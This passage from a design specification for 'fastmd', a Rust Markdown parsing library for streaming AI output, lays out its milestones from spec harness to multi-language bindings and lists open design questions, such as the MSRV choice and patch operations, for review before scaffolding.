| :-------------------------------------------------------------------------------- | :-------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | :--------------------------------------------------------------------------------------------------------------- |
| **M0: Workspace & Spec Harness**                                                  | Cargo workspace layout, CI workflow, `spec/commonmark-0.31.2.json` + `spec/gfm-0.29.json` loader + streaming-equivalence harness.                                                 | Harness builds & runs all ~670+ spec cases (initially failing/tracked).                                          |
| **M1: `fastmd-core` Strict Engine**                                               | SIMD scanners, hybrid block/inline arena, stateful block stack, linear-time inline parser, `StrictEventual` + `AppendOnly`, basic HTML output for spec verification.              | **100% pass rate** on CommonMark 0.31.2 + GFM 0.29 (static + all streaming splits) + linear-time DoS gate green. |
| **M2: AI Extensions, `SmartHeal` & Security**                                     | Math, Alerts, Footnotes, Semantic XML blocks, Fence metadata, Citations, `ProvisionalMode::SmartHeal`, `SecurityProfile` (`StrictAi`/`StandardSafe`/`UnsafeRaw`) + `ImagePolicy`. | Full AI extension, provisional golden, and security/exfiltration test suites passing.                            |
| **M3: `fastmd-highlight` & `fastmd-math`**                                        | Line-stateful DFA/byte tokenizers (~28 langs + generic + trait) + optional `TeX → MathML` and `TeX → Unicode`.                                                                    | Highlight golden + incremental line-state equivalence tests passing; ≥150 MB/s throughput.                       |
| **M4: `fastmd-html`, `fastmd-term`, `fastmd-wire`, `fastmd-cli`, `fastmd-bench`** | Full 6-op HTML patch protocol, dual-mode TUI/ANSI terminal renderer, binary wire format, CLI tool, comparative static + streaming benchmarks.                                     | Beats baseline targets on streaming p99 latency and static throughput; CLI live demo working.                    |
| **M5: Phase 2 Bindings (TS & Python)**                                            | `@fastmd/wasm` (`slim`/`full`), `@fastmd/native` (NAPI-RS), `@fastmd/dom`, `@fastmd/react`, PyO3/maturin Python wheels.                                                           | Cross-language conformance & streaming benchmarks green; WASM bundle size within budget.                         |
| **M6: Phase 3 Bindings (C, PHP, Go)**                                             | `fastmd-ffi` (`fastmd.h`), `ext-php-rs` + PHP FFI, Go CGO + `wazero` fallback.                                                                                                    | Cross-language CI matrix green across Linux/macOS/Windows.                                                       |

---

## 11. Open Design Details to Confirm Before Scaffolding

Before we transition to **M0 (Workspace & Spec Harness)**, please review and let me know if you want to adjust any of these specifics:

1. **Rust Edition & MSRV:** Target Rust 2024 edition (MSRV 1.85+) for cleanest ergonomics, or pin an older MSRV (e.g., 1.80) for broader ecosystem compatibility?
2. **Spec Docs Location:** Once approved, should we commit this specification into the repo at `docs/ARCHITECTURE.md` as part of M0?
3. **Any missing features or adjustments** to the IR, patch ops (`AppendBlock` / `ReplaceBlock` / `AppendBlockContent` / `ReplaceBlockTail` / `RemoveBlock` / `SealBlock`), language list for `fastmd-highlight`, or security defaults?
